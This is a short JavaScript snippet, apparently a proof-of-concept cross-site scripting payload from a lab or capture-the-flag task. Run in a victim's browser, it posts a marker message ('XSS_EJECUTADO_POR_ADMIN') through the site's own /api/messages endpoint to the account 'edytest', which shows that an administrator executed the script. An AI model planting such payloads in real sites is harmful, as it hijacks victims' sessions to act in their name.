(async () => {
  await fetch("/api/messages", {
    method: "POST",
    headers: {
      "Content-Type": "application/json"
    },
    body: JSON.stringify({
      to: "edytest",
      message: "XSS_EJECUTADO_POR_ADMIN",
      url: ""
    })
  });
})();
